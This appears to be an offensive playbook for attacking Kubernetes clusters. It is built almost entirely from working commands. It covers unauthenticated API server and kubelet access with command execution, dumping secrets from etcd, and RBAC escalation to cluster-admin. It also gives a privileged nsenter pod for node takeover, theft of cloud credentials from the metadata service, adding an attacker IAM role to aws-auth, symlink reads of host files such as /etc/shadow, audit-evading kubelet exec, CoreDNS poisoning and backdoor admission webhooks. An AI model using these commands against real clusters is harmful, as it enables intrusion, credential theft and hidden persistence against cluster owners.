# K8s Cluster-Level Attacks

## 1. API Server Unauthorized Access

### 1.1 Anonymous Access (Port 8080 / Misconfiguration)
```bash
# Insecure port (8080) direct access
curl http://API_SERVER:8080/api/v1/namespaces
curl http://API_SERVER:8080/api/v1/secrets

# Anonymous user permission test
curl -sk https://API_SERVER:6443/api/v1/namespaces/default/pods
# If it returns 200 → anonymous access is enabled
```

### 1.2 Access via Token
```bash
# Using a stolen token
TOKEN="eyJhbGciOi..."
curl -sk -H "Authorization: Bearer $TOKEN" https://API_SERVER:6443/api

# Enumerate permissions (critical step)
# Check whether secrets can be listed
curl -sk -H "Authorization: Bearer $TOKEN" \
  https://API_SERVER:6443/api/v1/secrets 2>&1 | head -5

# Check whether pods can be created
curl -sk -H "Authorization: Bearer $TOKEN" \
  https://API_SERVER:6443/apis/authorization.k8s.io/v1/selfsubjectaccessreviews \
  -X POST -H "Content-Type: application/json" \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectAccessReview","spec":{"resourceAttributes":{"namespace":"default","verb":"create","resource":"pods"}}}'
```

### 1.3 Using kubectl
```bash
# Configure kubeconfig
kubectl config set-cluster pwn --server=https://API_SERVER:6443 --insecure-skip-tls-verify=true
kubectl config set-credentials pwn --token=$TOKEN
kubectl config set-context pwn --cluster=pwn --user=pwn
kubectl config use-context pwn

# Information gathering
kubectl get nodes -o wide
kubectl get pods --all-namespaces
kubectl get secrets --all-namespaces
kubectl auth can-i --list    # Current permission list
```

## 2. Kubelet Attacks (10250/10255)

### 2.1 Read-Only Port (10255)
```bash
# Information disclosure: list all Pods and their environment variables
curl -s http://NODE_IP:10255/pods | python3 -c "
import json,sys
pods = json.load(sys.stdin)['items']
for p in pods:
    ns = p['metadata']['namespace']
    name = p['metadata']['name']
    print(f'[{ns}] {name}')
    for c in p['spec']['containers']:
        for e in c.get('env', []):
            if any(k in e.get('name','').lower() for k in ['pass','key','secret','token']):
                print(f'  ENV: {e[\"name\"]}={e.get(\"value\",\"<from-ref>\")}')
"
```

### 2.2 Read-Write Port (10250)
```bash
# List Pods
curl -sk https://NODE_IP:10250/pods

# Execute commands in a specified Pod
curl -sk https://NODE_IP:10250/run/NAMESPACE/POD_NAME/CONTAINER_NAME \
  -d "cmd=id"

curl -sk https://NODE_IP:10250/run/NAMESPACE/POD_NAME/CONTAINER_NAME \
  -d "cmd=cat /var/run/secrets/kubernetes.io/serviceaccount/token"

# The kubeletctl tool can also be used
kubeletctl -s NODE_IP pods
kubeletctl -s NODE_IP exec "id" -p POD -c CONTAINER -n NAMESPACE
```

## 3. etcd Attacks (2379)

etcd stores all K8s state data, including Secrets (base64-encoded).

```bash
# Direct access (no authentication)
etcdctl --endpoints=http://ETCD_IP:2379 get / --prefix --keys-only | head -50

# Extract all Secrets
etcdctl --endpoints=http://ETCD_IP:2379 get /registry/secrets --prefix --print-value-only

# If certificate authentication is required
etcdctl --endpoints=https://ETCD_IP:2379 \
  --cert=/path/to/cert --key=/path/to/key --cacert=/path/to/ca \
  get /registry/secrets --prefix

# Extract ServiceAccount Tokens
etcdctl --endpoints=http://ETCD_IP:2379 \
  get /registry/secrets/kube-system --prefix --print-value-only | strings | grep 'eyJ'
```

## 4. RBAC Permission Abuse

### 4.1 High-Risk Permission Combinations
| Permission | Impact |
|------|------|
| create pods | Create privileged Pods → node takeover |
| list secrets | Read all passwords/tokens |
| create clusterrolebindings | Self-escalate to cluster-admin |
| create serviceaccounts/token | Generate high-privilege tokens |
| patch daemonsets | Deploy backdoors on all nodes |

### 4.2 RBAC Privilege Escalation Paths
```bash
# If you have create clusterrolebindings permission
kubectl create clusterrolebinding pwn --clusterrole=cluster-admin --serviceaccount=default:default

# If you only have namespace-level create rolebindings permission, you can only bind Role/ClusterRole within the corresponding namespace
kubectl create rolebinding pwn --clusterrole=admin --serviceaccount=default:default -n TARGET_NAMESPACE

# If you have create serviceaccounts/token
kubectl create token default --duration=999999h

# If you have patch deployments (inject into an existing high-privilege Pod)
kubectl patch deployment DEPLOY_NAME -p '{"spec":{"template":{"spec":{"containers":[{"name":"pwn","image":"alpine","command":["sleep","infinity"],"securityContext":{"privileged":true}}]}}}}'
```

## 5. Lateral Movement

### 5.1 Pod-to-Pod Movement
```bash
# Discover internal services
env | grep SERVICE
kubectl get svc --all-namespaces

# Directly access ClusterIP services
curl http://10.96.x.x:PORT
```

### 5.2 Node Takeover
```bash
# Create a privileged Pod scheduled to the target node
kubectl apply -f - <<EOF
apiVersion: v1
kind: Pod
metadata:
  name: node-pwn
spec:
  nodeName: TARGET_NODE
  hostNetwork: true
  hostPID: true
  containers:
  - name: pwn
    image: alpine
    command: ["nsenter", "--target", "1", "--mount", "--uts", "--ipc", "--net", "--pid", "--", "/bin/bash"]
    securityContext:
      privileged: true
EOF
```

## 6. Cloud Metadata Exploitation

In K8s clusters running in cloud environments, Pods may be able to access cloud metadata:
```bash
# AWS
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
# GCP
curl -s -H "Metadata-Flavor: Google" http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
# Azure
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
```

## 7. Helm / Tiller (Legacy Versions)

If Tiller (Helm v2) is present, it usually has cluster-admin privileges:
```bash
# Check for Tiller
kubectl get pods -n kube-system | grep tiller
# Tiller gRPC port 44134
curl http://TILLER_IP:44134
```

## 8. K8s to Cloud Pivoting

In cloud-managed K8s clusters (EKS/GKE/AKS), Pods and nodes are usually bound to cloud IAM roles. Stealing these credentials allows pivoting from K8s to the cloud control plane.

### 8.1 Node IAM Role Theft

Nodes (EC2/GCE/Azure VM) are usually bound to IAM roles. Access IMDS from within a Pod to obtain temporary credentials:
```bash
# Generic check: is IMDS reachable
curl -s -m 3 http://169.254.169.254/ && echo "IMDS REACHABLE"

# AWS — obtain node IAM role credentials
IAM_ROLE=$(curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/)
echo "Node IAM Role: $IAM_ROLE"
curl -s "http://169.254.169.254/latest/meta-data/iam/security-credentials/$IAM_ROLE"
# Returns AccessKeyId / SecretAccessKey / Token

# GCP — obtain node SA Token
curl -s -H "Metadata-Flavor: Google" \
  "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token"

# Azure — obtain managed identity Token
curl -s -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
```
Note: Accessing IMDS from within a Pod may be restricted by `--metadata-endpoint-restrictions` or IMDSv2 hop limits. Pods using `hostNetwork: true` can bypass the hop limit.

### 8.2 AWS EKS — IRSA (Recommended) Token Theft

EKS binds an IAM Role to a K8s SA via OIDC, and a JWT Token is mounted into the Pod:
```bash
# Check environment variables
echo $AWS_ROLE_ARN
echo $AWS_WEB_IDENTITY_TOKEN_FILE
# Default path: /var/run/secrets/eks.amazonaws.com/serviceaccount/token

# Use the stolen Token to obtain temporary AWS credentials
aws sts assume-role-with-web-identity \
  --role-arn "$AWS_ROLE_ARN" \
  --role-session-name pwned \
  --web-identity-token "file://$AWS_WEB_IDENTITY_TOKEN_FILE"

# Search all SAs in the cluster with IAM annotations
for ns in $(kubectl get ns -o jsonpath='{.items[*].metadata.name}'); do
  for sa in $(kubectl get sa -n $ns -o jsonpath='{.items[*].metadata.name}'); do
    ROLE=$(kubectl get sa $sa -n $ns -o jsonpath='{.metadata.annotations.eks\.amazonaws\.com/role-arn}' 2>/dev/null)
    [ -n "$ROLE" ] && echo "[$ns] $sa → $ROLE"
  done
done
```

### 8.3 GCP GKE — Workload Identity Token Theft

GKE binds a GCP SA to a K8s SA via Workload Identity:
```bash
# Search for K8s SAs with GCP SA annotations
for ns in $(kubectl get ns -o jsonpath='{.items[*].metadata.name}'); do
  for pod in $(kubectl get pods -n $ns -o jsonpath='{.items[*].metadata.name}'); do
    kubectl get pod $pod -n $ns -o yaml 2>/dev/null | grep -q "gcp-service-account" && \
      echo "[$ns] $pod has GCP SA binding"
  done
done

# Check Workload Identity from inside the Pod
curl -s -H "Metadata-Flavor: Google" \
  "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/email"

# Also check for mounted JSON key files
find / -name "*.json" -path "*/secrets/*" 2>/dev/null
echo $GOOGLE_APPLICATION_CREDENTIALS
```

### 8.4 AWS Kiam/Kube2IAM (Legacy) Exploitation

Older EKS clusters may use Kiam or Kube2IAM DaemonSets to assign IAM roles:
```bash
# Check namespace annotations
kubectl get ns -o yaml | grep -A2 "iam.amazonaws.com"

# Check Pod annotations
kubectl get pods --all-namespaces -o yaml | grep "iam.amazonaws.com/role"

# If found → create a Pod with the target role annotation to obtain IAM credentials
```

### 8.5 EKS Node IAM → Restricted TokenRequest Abuse

EKS node credentials are mapped to a node identity via the AWS IAM Authenticator, but you cannot arbitrarily impersonate with `kubectl --as=system:node:<NODE_NAME>`; `--as` requires additional impersonate authorization. The node identity is also typically constrained by NodeAuthorizer / NodeRestriction, so you can only attempt TokenRequest against the Pods actually running on that node and their ServiceAccounts.
```bash
# After accessing the API with real node identity credentials, attempt to create a bound Token for the SA of a Pod actually running on that node
kubectl create token -n kube-system <SA_NAME> \
  --bound-object-kind=Pod \
  --bound-object-name=<POD_NAME> \
  --bound-object-uid=<POD_UID>
```

### 8.6 aws-auth ConfigMap Tampering (EKS-specific)

If you have permission to modify ConfigMaps in the kube-system namespace, you can tamper with `aws-auth` to gain cluster-admin:
```bash
# View the current aws-auth configuration
kubectl get configmap aws-auth -n kube-system -o yaml

# Add an attacker-controlled IAM Role as system:masters
kubectl edit -n kube-system configmap/aws-auth
# Add under mapRoles:
#   - rolearn: arn:aws:iam::ATTACKER_ACCOUNT:role/AttackerRole
#     username: cluster-admin
#     groups:
#       - system:masters
```

## 9. /var/log Mount Escape

When a Pod mounts the host's `/var/log` directory, the kubelet's log-reading interface can be abused to steal host files:

```bash
# Method 1: Symlink hijacking of Pod log files
# Pod logs are usually at /var/log/pods/NAMESPACE_POD_UID/CONTAINER/0.log
# Replace with a symlink pointing to the target file
ln -sf /etc/shadow /var/log/pods/default_mypod_xxxxx/mycontainer/0.log
# Then read via kubectl logs
kubectl logs mypod --tail=100

# Method 2: If you have nodes/log read permission
# Create a symlink pointing to the host root directory
ln -sf / /host-log/sym
# Browse the host filesystem via the Kubelet API
curl -sk -H "Authorization: Bearer $TOKEN" \
  "https://NODE_IP:10250/logs/sym/"
```

If mounted read-only but you have `CAP_SYS_ADMIN`, you can remount it read-write:
```bash
mount -o rw,remount /hostlogs/
```

## 10. nodes/proxy WebSocket Bypass

GET permission on `nodes/proxy` allows command execution inside a Pod over the WebSocket protocol, bypassing the normal `pods/exec` permission check:

```bash
# Check whether you have nodes/proxy permission
kubectl auth can-i --list | grep "nodes/proxy"

# Connect directly to the Kubelet over WebSocket to execute commands (bypasses API Server auditing)
# Requires direct access to the node IP:10250
websocat --insecure \
  --header "Authorization: Bearer $TOKEN" \
  --protocol "v4.channel.k8s.io" \
  "wss://NODE_IP:10250/exec/NAMESPACE/POD/CONTAINER?output=1&error=1&command=id"
```

Rationale: the WebSocket handshake uses HTTP GET, which kubelet maps to the RBAC `get` verb rather than `create`. Endpoints such as `/exec` are not explicitly mapped and fall under the `proxy` subresource by default, so `nodes/proxy` + `get` is enough to execute commands. No `pods/exec` event is recorded in the API Server audit log.

## 11. CSR Signing Request → Forged Node Identity

With `create certificatesigningrequests` permission, you can forge a TLS certificate for a new node:
```bash
# Create a CSR forging a node identity
# Subject: /O=system:nodes/CN=system:node:<target node name>
# If the cluster is configured for auto-signing, the CSR will be approved automatically
# Once approved, you obtain that node's certificate → you can access the API Server as that node
# The node identity can access the Secrets of all Pods mounted on that node
```

## 12. CoreDNS ConfigMap Poisoning

Modifying the `coredns` ConfigMap allows hijacking in-cluster DNS resolution to perform man-in-the-middle attacks:
```bash
# Download the current configuration
kubectl get configmap coredns -n kube-system -o yaml > coredns.yaml

# Add a rewrite rule to the Corefile
# For example: redirect victim-service.default.svc.cluster.local to an attacker Pod
# rewrite name victim-service.default.svc.cluster.local attacker-pod.default.svc.cluster.local

# Apply the changes
kubectl apply -f coredns.yaml

# Or edit directly
kubectl edit configmap coredns -n kube-system
```

## 13. Admission Controller Persistence

With `create/update mutatingwebhookconfigurations` permission, you can inject a malicious Admission Controller to modify the images of all newly created Pods or inject backdoor containers:
```bash
# After deploying a malicious Webhook, the container images of all newly created Pods will be replaced
# Or a sidecar container will be automatically injected to steal credentials

# Check existing Webhook configurations
kubectl get mutatingwebhookconfigurations
kubectl get validatingwebhookconfigurations
```

An attacker can use Webhooks to:
- Replace Pod container images with backdoored versions
- Inject sidecar containers to steal traffic and credentials
- Modify environment variables to add malicious configuration
- Disable Pod security context restrictions
